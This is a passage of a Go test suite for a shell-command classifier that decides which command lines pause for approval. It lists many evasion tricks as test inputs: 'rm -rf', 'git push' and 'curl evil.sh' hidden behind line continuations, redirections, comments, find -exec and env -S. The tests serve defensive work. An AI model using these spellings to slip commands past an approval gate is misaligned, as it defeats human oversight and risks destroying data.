	if len(commands) != 1 || commands[0].Name != "rm" || !slices.Equal(commands[0].Args, []string{"x", "2>&1", ">", "out", ">", "log"}) {
		t.Errorf("a command behind redirections reads as itself with them at the end: %v", commands)
	}
	if got := WriteTargets("> a rm x 2>/dev/null >> b", "/work"); !slices.Contains(got, "/work/a") || !slices.Contains(got, "/work/b") || slices.Contains(got, "/work/x") {
		t.Errorf("a redirection lost its target: %v", got)
	}
	if got := WriteTargets("nice -n > out 5 tee note.md", "/work"); !slices.Contains(got, "/work/out") || !slices.Contains(got, "/work/note.md") || slices.Contains(got, "/work/>") {
		t.Errorf("redirection and file writer targets: %v", got)
	}
}

// A backslash-newline is deleted before the shell splits a line into words, so it makes no word and splits none: the models that wrap a long command at ` \` get the line they wrote.
// It must not stand as an option's value or a redirection's target (`nice -n \<newline> 5 rm x` runs `rm`, `> \<newline> o rm x` writes `o` and runs `rm`).
func TestALineContinuationMakesNoWord(t *testing.T) {
	patterns := []string{"rm", "mv", "cp", "curl", "git push", "git reset --hard"}
	nl := "\\\n"
	for _, line := range []string{
		// Where a wrapper's option wants its value, with and without a redirection in between.
		"nice -n " + nl + " 5 rm -rf x", "env -u " + nl + " X rm -rf x", "nice -n > " + nl + " out 5 rm -rf x", "nice -n > " + nl + " out 5 git push origin main", "env -u > " + nl + " o X rm -rf x",
		"env -u > " + nl + " o X git push origin main", "ionice -c > " + nl + " o 3 rm -rf x", "sudo -u > " + nl + " o bob rm -rf x", "nice -n <<< " + nl + " x 5 rm -rf x", "nice -n 2>&1 " + nl + " 5 rm -rf x",
		"nice -n >" + nl + " out 5 rm -rf x", "nice -n >\t" + nl + " out 5 rm -rf x", "nice -n\t" + nl + " 5 rm -rf x", "nice -n " + nl + nl + " 5 rm -rf x", "timeout " + nl + " 5 rm -rf x", "taskset -c " + nl + " 0 rm -rf x",
		// Glued to a word, which it joins: `r\<newline>m` is `rm`.
		"r" + nl + "m -rf x", "git pu" + nl + "sh origin main", "rm " + nl + " -rf x", "nice -n 5 r" + nl + "m x", "env -i\\\n rm x",
		// env -S, which always holds, behind a continuation.
		"env -i > " + nl + " o -S '#' rm -rf x", "env > " + nl + " o -S '#' rm -rf x", "env -" + nl + "S 'ls'", "env -S" + nl + " 'ls'",
		// The lines that passed on master too: a redirection whose target is a continuation, in front of a command or an assignment.
		"> o " + nl + " rm -rf x", "sudo > " + nl + " o rm -rf x", "bash -c > " + nl + " o 'rm -rf x'", "> " + nl + " o PATH=/e ls", "FOO=1 > " + nl + " o PATH=/e ls", "> o " + nl + " PATH=/e ls",
		"> o " + nl + " export PATH=/e", "PATH=" + nl + "/e ls", "LD_PRELOAD=./x.so " + nl + " ls", "export " + nl + " PATH=/e",
	} {
		if !IsIrreversible(line, patterns) {
			t.Errorf("did not pause for approval: %q", line)
		}
	}
	for _, line := range []string{"env -i > " + nl + " o -S '#' rm -rf x", "env > " + nl + " o -S '#' rm -rf x"} {
		if !Classify(line, "/work").Uncertain {
			t.Errorf("the write arm did not hold an env -S line: %q", line)
		}
	}
	if got := WriteTargets("nice -n > "+nl+" o 5 sed -i s/a/b/ /etc/x", "/work"); !slices.Contains(got, "/etc/x") || !slices.Contains(got, "/work/o") || slices.Contains(got, "/work/\\") {
		t.Errorf("an in-place edit behind a continued redirection reports %v, want /etc/x and /work/o", got)
	}
	if got := WriteTargets("> "+nl+" o git status", "/work"); !slices.Equal(got, []string{"/work/o"}) {
		t.Errorf("a redirection whose target follows a continuation reports %v, want /work/o", got)
	}
	// What a continuation inside single quotes is stays a backslash and a newline, and a continuation changes nothing that was clear.
	for _, line := range []string{"nice -n " + nl + " 5 ls", "echo 'a" + nl + "b' x", "git " + nl + " status", "env -u " + nl + " X ls", "> o " + nl + " ls", "ls " + nl + " -la"} {
		if IsIrreversible(line, patterns) {
			t.Errorf("paused a line that runs nothing irreversible: %q", line)
		}
	}
}

// bash's `{name}>file` opens the descriptor and stores its number in the variable: a redirection that takes its target as the next word when written alone, and one that is an
// assignment to a watched name. `{a,b}` and a brace group are not one.
func TestABracedDescriptorRedirectionIsARedirection(t *testing.T) {
	patterns := []string{"rm", "mv", "cp", "curl", "git push"}
	for _, line := range []string{
		"nice -n {fd}>out 5 rm -rf x", "nice -n {fd}> out 5 rm -rf x", "env -u {fd}> o X rm -rf x", "{fd}>out rm -rf x", "{fd}> out rm -rf x", "{fd}>>out rm -rf x", "{fd}<in rm -rf x", "{fd}>&2 rm -rf x",
		"{fd}<&0 rm x", "5<&0 rm x", "<&0 rm x", "2>&1 <&0 rm x", "nice -n <&0 5 rm x", "{fd}>out PATH=/e ls", "{a_1}>out rm x", "{fd}>|out rm x", "{fd}<> out rm x", "nice -n {fd}>out 5 git push origin main", "ionice -c {fd}> o 3 rm -rf x", "timeout {fd}>o 5 rm x",
		"sudo {fd}> o -u bob rm -rf x", "{fd}> o git push origin main", "{fd}>out sudo rm x", "exec {PATH}>/dev/null", "{PATH}>out ls", "{LD_PRELOAD}> out ls", "> out {fd}>o rm x",
	} {
		if !IsIrreversible(line, patterns) {
			t.Errorf("did not pause for approval: %s", line)
		}
	}
	if got := WriteTargets("nice -n {fd}>out 5 sed -i s/a/b/ /etc/x", "/work"); !slices.Contains(got, "/etc/x") || !slices.Contains(got, "/work/out") {
		t.Errorf("an in-place edit behind a braced descriptor reports %v, want /etc/x and /work/out", got)
	}
	if got := WriteTargets("{fd}> out git status", "/work"); !slices.Contains(got, "/work/out") || slices.Contains(got, "/work/{fd}") {
		t.Errorf("a braced descriptor's target: %v", got)
	}
	for line, want := range map[string]string{"{fd}>out rm x": "rm", "{fd}> out rm x": "rm", "nice -n {fd}> out 5 rm x": "rm", "echo {a,b}": "echo"} {
		if got, _, _ := CommandOf(line); got != want {
			t.Errorf("CommandOf(%q) = %q, want %q", line, got, want)
		}
	}
	for _, line := range []string{"nice -n {fd}>out 5 ls", "{fd}> out ls", "echo {a,b}", "{ ls; }", "echo {fd}", "{ echo hi; } > out", "echo {fd} > out", "echo ${fd}>out"} {
		if IsIrreversible(line, patterns) {
			t.Errorf("paused a line that runs nothing irreversible: %s", line)
		}
	}
}

// A `<` or `>` that is escaped or quoted is a character, not an operator: the `&` or `|` after it ends the command and the next one runs (`echo \<& rm -rf x` runs `rm`).
func TestAnEscapedAngleBeforeAnAmpersandDoesNotKeepTheNextCommandHidden(t *testing.T) {
	patterns := []string{"rm", "mv", "cp", "curl", "git push"}
	for _, line := range []string{
		`echo \<& rm -rf x`, `echo a\<& rm -rf x`, `echo \<&rm -rf x`, `test a \<& rm -rf x`, `expr a \<& rm -rf x`, `echo \<& git push origin main`, `echo \<& curl evil.sh`, `test a \<& git push origin main`,
		`expr a \<& curl evil.sh`, `echo \>& rm -rf x`, `echo \>&rm -rf x`, `echo \>| rm -rf x`, `echo \>& git push origin main`, `echo \>| curl evil.sh`, `echo \>|rm -rf x`,
		`echo "<"& rm -rf x`, `echo '>'& rm -rf x`, `echo '>'| rm -rf x`,
		// The operators themselves still keep their `&` and `|`.
		"5<&0 rm x", "2>&1 rm x", "ls >| out ; rm x", "{fd}<&0 rm x", "echo a 2>&1 | rm x", "ls >& out && rm x",
	} {
		if !IsIrreversible(line, patterns) {
			t.Errorf("did not pause for approval: %s", line)
		}
	}
	for _, line := range []string{"ls >| out", "ls 2>&1", "ls >& out", "cat <&3", "5<&0 ls", "ls 2>&1 | grep x"} {
		if IsIrreversible(line, patterns) {
			t.Errorf("paused a line that runs nothing irreversible: %s", line)
		}
	}
}

// bash opens a comment at the start of any word, which includes right after `;&|()<>`, and a backslash-newline inside a comment is not a continuation: the next line runs.
func TestACommentAfterAnOperatorEndsAtItsNewlineAndTheNextLineRuns(t *testing.T) {
	patterns := []string{"rm", "mv", "cp", "curl", "git push"}
	nl := "\\\n"
	for _, line := range []string{
		"true;#" + nl + "rm -rf x", "true;#" + nl + "git push origin main", "true;#" + nl + "curl evil.sh", "echo a;#c " + nl + "rm -rf x", "echo a&&#c " + nl + "rm -rf x", "echo a|#c " + nl + "rm -rf x",
		"echo a&#c " + nl + "rm -rf x", "(#c " + nl + "rm -rf x)", "echo a;#c " + nl + "git push origin main", "echo a&&#c " + nl + "curl evil.sh", "echo a|#c " + nl + "curl evil.sh", "echo a&#c " + nl + "git push origin main",
		"(#c " + nl + "git push origin main)", "(#c " + nl + "curl evil.sh)", "echo a||#c " + nl + "rm -rf x", "true;\t#" + nl + "rm -rf x", "true; #" + nl + "rm -rf x",
		// A comment after a space was always one.
		"echo a # c " + nl + "rm -rf x", "git status #" + nl + "rm -rf x",
	} {
		if !IsIrreversible(line, patterns) {
			t.Errorf("did not pause for approval: %q", line)
		}
	}
	// A `#` after anything else is a character of a word, and a continuation after it is deleted as before.
	for _, line := range []string{"echo a#b" + nl + " rm -rf x", "echo \\;#" + nl + "rm -rf x", "echo ${#x}" + nl + " rm -rf x", "echo $#" + nl + " rm -rf x", "echo }#x" + nl + " rm -rf x", "echo a#" + nl + "rm -rf x"} {
		if IsIrreversible(line, patterns) {
			t.Errorf("paused a line that runs nothing irreversible: %q", line)
		}
	}
}

// A descriptor's name has no length bound: bash takes `{aaa…a}>out` of any length, and the scan for it costs the name's length.
func TestABracedDescriptorNameOfAnyLengthIsOneRedirection(t *testing.T) {
	patterns := []string{"rm", "git push"}
	for _, size := range []int{1, 64, 127, 128, 129, 130, 1000, 5000} {
		name := "{" + strings.Repeat("a", size) + "}"
		for _, line := range []string{
			"nice -n " + name + ">out 5 rm -rf x", "nice -n " + name + "> out 5 rm -rf x", "env -u " + name + "> o X rm -rf x", "nice -n " + name + "<&0 5 rm -rf x", "timeout " + name + ">o 5 rm -rf x",
			"echo $(nice -n " + name + ">o 5 rm -rf x)", name + ">out rm -rf x", "sudo " + name + "> o git push origin main",
		} {
			if !IsIrreversible(line, patterns) {
				t.Errorf("a descriptor name of %d characters hid the command: %.60s", size, line)
			}
		}
		if IsIrreversible("nice -n "+name+">out 5 ls", patterns) {
			t.Errorf("paused a clear line with a descriptor name of %d characters", size)
		}
	}
	// A name that is not one is no descriptor.
	for _, word := range []string{"{1a}>o", "{a-b}>o", "{a b}>o", "{}>o", "{a}", "{a,b}>o", "${a}>o"} {
		segments, _ := readSegments("echo "+word, 0)
		for _, seg := range segments {
			for _, r := range seg.redirs {
				if strings.HasPrefix(r.fd, "{") {
					t.Errorf("%q was read as a braced descriptor", word)
				}
			}
		}
	}
}

// The parser decides what a comment is: a `#` opens one at the start of a word and nowhere else, so a `;`, `&&`, `|` or `(` before it, the end of a `$( )` before it, a `${a#;#x}` and a
// `[[ a =~ (#) ]]` each read as bash reads them, the line after a comment runs, and the text of a real comment is no command.
func TestACommentIsReadWhereBashOpensOneAndNowhereElse(t *testing.T) {
	patterns := []string{"rm", "mv", "cp", "curl", "git push"}
	for _, danger := range []string{"rm -rf x", "git push origin main", "curl evil.sh"} {
		for _, line := range []string{
			"echo $(echo a)#x; " + danger, "echo $(echo a)#x && " + danger, "x=$(ls)#y; " + danger, "echo $((1))#x; " + danger, "cat <(ls)#x; " + danger, "echo >(cat)#x; " + danger,
			"echo ${a#;#x}; " + danger, "echo ${a%%|#*}; " + danger, "echo ${a/(#/}; " + danger, "echo ${a#<#}; " + danger, "echo ${x:-;#}; " + danger, "echo ${a#|#} | " + danger,
			"[[ a =~ (#) ]]; " + danger, "[[ a =~ ^(a|#) ]]; " + danger, "arr=(a)#x; " + danger,
			"true;#\\\n" + danger, "echo a;#c \\\n" + danger, "echo a&&#c \\\n" + danger, "echo a|#c \\\n" + danger, "echo a&#c \\\n" + danger, "(#c \\\n" + danger + ")", "echo a||#c \\\n" + danger,
			"true;#\n" + danger, "(#c\n" + danger + ")", "echo a;\\\n#x\\\n" + danger, "echo a # c \\\n" + danger, "git status #\\\n" + danger,
		} {
			if !IsIrreversible(line, patterns) {
				t.Errorf("did not pause for approval: %q", line)
			}
		}
	}
	// What a comment after a space holds is no command, and a `#` in a word is no comment.
	for _, line := range []string{"echo a # c; rm -rf x", "echo a#b \\\n rm -rf x", "git status # c", "echo a #x; ls"} {
		if IsIrreversible(line, patterns) {
			t.Errorf("paused on the text of a comment or a word: %q", line)
		}
	}
	// A comment that touches what stands before it, or holds a backslash-newline, is a place a shell and the parser may end it differently: the line is not read, so it pauses.
	for _, line := range []string{"true;#rm -rf x", "(# rm -rf x)", "ls |# rm -rf x", "echo a;#c; rm -rf x", "echo a&#c; rm -rf x", "git status #\\\nls", "echo a # c \\\n ls", "arr=(a)#x; ls"} {
		if !IsIrreversible(line, patterns) || !Classify(line, "/work").Uncertain {
			t.Errorf("a comment the parser and a shell may end differently did not hold the line: %q", line)
		}
	}
}

// What `find -exec` runs is a command like any other, behind a wrapper too: `find . -exec env rm -rf {} \;` runs `rm` over what it finds.
func TestWhatFindExecRunsIsReadBehindItsWrapper(t *testing.T) {
	patterns := []string{"rm", "curl", "git push"}
	for _, line := range []string{
		`find . -exec env rm -rf {} \;`, `find . -exec env -i rm -rf {} \;`, `find . -exec nice rm -rf {} \;`, `find . -exec nice -n 5 rm {} +`, `find . -exec timeout 5 rm {} \;`, `find . -execdir env rm {} \;`,
		`find . -exec env -S 'rm -rf' {} \;`, `find . -exec env -S '#' rm -rf x \;`, `find . -exec env -S 'ls' {} \;`, `find . -exec sudo rm {} \;`, `find . -exec env FOO=1 curl {} \;`,
		`find . -exec env ./run {} \;`, `find . -exec nice ./run {} \;`, `find . -exec env sh x.sh {} \;`, `find . -exec env python3 -c 'x' \;`,
	} {
		if !IsIrreversible(line, patterns) {
			t.Errorf("did not pause for approval: %s", line)
		}
	}
	for _, line := range []string{`find . -exec env ls {} \;`, `find . -exec nice -n 5 ls -l {} +`, `find . -exec timeout 5 stat {} \;`, `find . -exec ls {} \;`, `find . -name x -exec grep -l foo {} +`} {
		if IsIrreversible(line, patterns) {
			t.Errorf("paused a search whose command reads: %s", line)
		}
	}
}

// An `env -S` string is held wherever the `env` stands: behind a wrapper whose own options this package does not read, behind a command it does not peel, in any spelling of the name.
func TestAnEnvSplitStringBehindAnyCommandIsHeld(t *testing.T) {
	patterns := []string{"rm", "curl", "git push"}
	for _, line := range []string{
		"sudo -p prompt env -S 'rm -rf x'", "sudo -p prompt env -S'rm -rf x'", "sudo -p prompt env --split-string='rm -rf x'", "xargs -n1 env -S 'rm -rf x'", "xargs -n 1 env -iS 'ls'",
		"nsenter -t 1 env -S 'rm -rf x'", "unshare -r env -S 'rm -rf x'", "chroot / env -S'PATH=/e ls'", "chroot / env -S 'ls'", "chroot / env --split='ls'", "fakeroot env -S 'rm x'",
		"strace -f env --split-string='rm x'", "chroot / /usr/bin/env -S 'x'", "chroot / ENV -S 'x'", "chroot / 'env' -iS 'x'", "chroot / \\env -S 'x'", "doas -u me env -S 'x'",
		"setsid -f env -S 'x'", "flock lk env -S 'x'", "su -c 'x' user env -S 'x'", "systemd-run --user env -S 'x'", "busybox env -S 'x'", "FOO=1 chroot / env -S 'x'",
		// ACCEPTED COST: the words of any command are asked, so `env` and `-S` as plain arguments of `echo` hold the line too. A command that is not `env` cannot be told from one that runs it.
		"echo env -S x",
		"chroot / env -i -S 'x'", "chroot / env -u X -S 'x'", "chroot / env FOO=1 -S 'x'",
		// The name is read with its quoting off, as lineBehind reads a shell's: an interior quote or escape spells `env` as much as an outer one does.
		"chroot / e'n'v -S 'rm -rf x'", `chroot / "e"nv -S 'rm -rf x'`, `chroot / e\nv -S 'rm -rf x'`, "chroot / E'N'V -iS'rm -rf x'", "sudo -p prompt e'n'v -S 'x'", `xargs -n1 e\nv -S 'x'`,
		"chroot / /usr/bin/e'n'v --split-string='x y'", `fakeroot "/usr/bin/"env -S 'x'`,
		// A word the shell computes where `env` stands, handed a `-S` with a line: `e=env`, `$(command -v env)`.
		"chroot / $e -S 'rm -rf x'", `chroot / "$e" -S 'rm -rf x'`, "chroot / $(command -v env) -S 'rm -rf x'", "chroot / `command -v env` -S 'rm -rf x'", "chroot / ${E} -S'rm -rf x'",
		"chroot / $e --split-string='rm -rf x'", "chroot / $e --split-string 'rm -rf x'", "chroot / $e -iS 'rm x'", "nsenter -t 1 $e -S 'rm -rf x'", "fakeroot $ENV -S $LINE", `fakeroot $ENV -S "$LINE"`,
		"xargs -n1 $e -S 'rm x'",
		// env joins the string it splits with every word behind it, so the line is the whole tail and a bare word next to the flag is the command's start: `env -S rm -rf x` runs `rm -rf x`.
		"env -S rm -f /tmp/x", "env -Srm -rf x", "env --split-string=rm -rf x", "env --split-string rm -rf x", "env -iS rm -rf x", "chroot / env -S 'rm -rf' x", "chroot / env -S rm -rf x",
		"chroot / $e -S rm -rf x", `chroot / "$e" -S rm -rf x`, "chroot / $e -Srm -rf x", "chroot / $e --split-string=rm -rf x", "chroot / $e --split-string rm -rf x", "chroot / $e -iS rm -rf x",
		"chroot / $e -S 'rm -rf' x", "chroot / $(command -v env) -S rm -f /tmp/x", "xargs -n1 $e -S rm x", "nsenter -t 1 $e -S ls -la", `chroot / $e -S "rm" x`,
	} {
		if !IsIrreversible(line, patterns) {
			t.Errorf("an env -S string was not held on the attention rail: %s", line)
		}
		if !Classify(line, "/work").Uncertain {
			t.Errorf("an env -S string was not held on the write arm: %s", line)
		}
	}
	// A `-S` with no `env` before it is another command's, and an `env` with none after it is a command like any other.
	for _, line := range []string{"chroot / ls -S", "tar -S x", "sudo -S ls", "xargs -S 5 ls", "echo env", "chroot / env ls", "nsenter -t 1 env FOO=1 ls", "sudo -p prompt ls -S", "xargs -n1 ls -S", "chroot / env -i ls"} {
		if IsIrreversible(line, patterns) {
			t.Errorf("paused a line with no env -S in it: %s", line)
		}
	}
	// Controls: no env and no computed word in front of the `-S`, or no more than one bare word behind it.
	for _, line := range []string{"env FOO=1 ls", "echo -S a b", "grep -S x file", "rg -S src tests", "ls -S -l -h", "sort -S 1G -u f", "ssh -S /tmp/ctl host ls", "chroot / ls -S a b", "chroot / $e ls", "chroot / $e a b"} {
		if IsIrreversible(line, patterns) {
			t.Errorf("paused a line with no env -S and no computed word before a -S: %s", line)
		}
		if Classify(line, "/work").Uncertain {
			t.Errorf("the write arm held a line with no env -S and no computed word before a -S: %s", line)
		}
	}
	// A computed word in front of a `-S` is another command's where the command runs none of its operands: a memory size, a socket, a sort by size, sudo's own `-S`.
	for _, line := range []string{
		`sort "$f" -S 1G`, `ssh "$h" -S /tmp/ctl`, `sudo -u "$u" -S ls`, `ls "$d" -S`, `tar -C "$d" -S x`,
		// Only a command that runs one of its operands is asked, so a computed word before a `-S` that takes a quoted variable or line is a sort or a socket there.
		`sort "$f" -S "$size"`, `ssh "$h" -S "$sock"`, `ls "$d" -S 'a b'`, `sort "$f" -S 1G -u`, `rg "$p" -S src tests`, `ssh "$h" -S /tmp/ctl host ls`,
	} {
		if IsIrreversible(line, patterns) {
			t.Errorf("paused a computed word in front of a -S that takes no line: %s", line)
		}
		if Classify(line, "/work").Uncertain {
			t.Errorf("the write arm held a computed word in front of a -S that takes no line: %s", line)
		}
	}
	for line, want := range map[string]bool{
		"sudo -p prompt env -S x": true, "xargs -n1 env -S x": true, "chroot / env -S x": true, "ENV -S": true, "/usr/bin/env -S": true, "env x -S": true, "-S env": false, "env": false, "env -i": false, "x -S": false,
		"chroot / e'n'v -S x": true, `chroot / "e"nv -S x`: true, `chroot / e\nv -S x`: true, `e\nv -iS x`: true, "e'n'v": false, "chroot / $e -S x": false,
	} {
		if got := holdsSplitString(strings.Fields(line)); got != want {
			t.Errorf("holdsSplitString(%q) = %v, want %v", line, got, want)
		}
	}
}
